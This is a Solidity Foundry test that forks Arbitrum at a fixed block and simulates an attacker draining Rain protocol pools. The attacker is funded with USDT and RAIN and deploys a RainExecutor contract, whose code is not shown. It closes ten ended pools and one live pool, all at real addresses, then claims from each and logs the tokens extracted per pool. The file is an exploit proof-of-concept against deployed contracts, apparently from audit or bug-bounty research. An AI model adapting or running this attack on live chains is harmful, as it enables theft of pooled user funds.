// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import "forge-std/Test.sol";
import {RainExecutor} from "../src/RainExecutor.sol";
interface IERC20 { function balanceOf(address) external view returns(uint256); function transfer(address,uint256) external returns(bool); }
contract RainPerPoolTest is Test {
    uint256 constant PIN=535522070;
    address constant USDT=0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9;
    address constant RAIN=0x25118290e6A5f4139381D072181157035864099d;
    address constant LIVE=0x0000ee6167936E03B58d80D2F4a3A5B6EEC86f6f;
    address attacker=address(0xBEEF);
    function setUp() public { vm.createSelectFork(vm.envString("ARB_RPC_URL"), PIN); }
    function testPerPool() public {
        address[] memory ended = new address[](10);
        ended[0]=0x729bF9bcf0ef11dF5C33a3597A58BCDc270bD2C7;
        ended[1]=0x5969e2ae7aFBb090c3ac891f67C8A6546dA62251;
        ended[2]=0x55f6f5C74EBfd2b97CDC34DF8DE6613F43B25bd5;
        ended[3]=0xA7e262C2951A04BaD026F404aacce7c3ea0E25D0;
        ended[4]=0x4038233aF33e3967f98DbB9e2f0284918029fBC6;
        ended[5]=0x748458aE0e6f18aB5938EeBf71e430045bDC8914;
        ended[6]=0x37FCb3eAC003da322F78A819e7Ef37b2eCEfaA32;
        ended[7]=0x02d233e1d20e6cAbcba330e4c72De6ee4382aE43;
        ended[8]=0x64c78a44dCFeB47B408934C4430B681e84994F98;
        ended[9]=0x373294BC2f56e495714C19C4E94e28dD7b89df66;
        deal(USDT, attacker, 10000e6);
        deal(RAIN, attacker, 1000000e18);
        vm.startPrank(attacker);
        RainExecutor ex = new RainExecutor();
        IERC20(USDT).transfer(address(ex), 1000e6);
        IERC20(RAIN).transfer(address(ex), 1000000e18);
        ex.closeInvalid(ended);
        ex.closeLive(LIVE,3,3e6);
        vm.stopPrank();
        vm.warp(block.timestamp + 7202);
        address[] memory all = new address[](11);
        for (uint i=0;i<10;i++) all[i]=ended[i];
        all[10]=LIVE;
        uint256 prevU=IERC20(USDT).balanceOf(address(ex));
        uint256 prevR=IERC20(RAIN).balanceOf(address(ex));
        for (uint i=0;i<all.length;i++) {
            address[] memory one = new address[](1); one[0]=all[i];
            vm.prank(attacker);
            ex.claimAll(one);
            uint256 nu=IERC20(USDT).balanceOf(address(ex));
            uint256 nr=IERC20(RAIN).balanceOf(address(ex));
            emit log_named_address("pool", all[i]);
            emit log_named_uint("usdt_delta", nu>=prevU?nu-prevU:0);
            emit log_named_uint("rain_delta", nr>=prevR?nr-prevR:0);
            prevU=nu; prevR=nr;
        }
    }
}
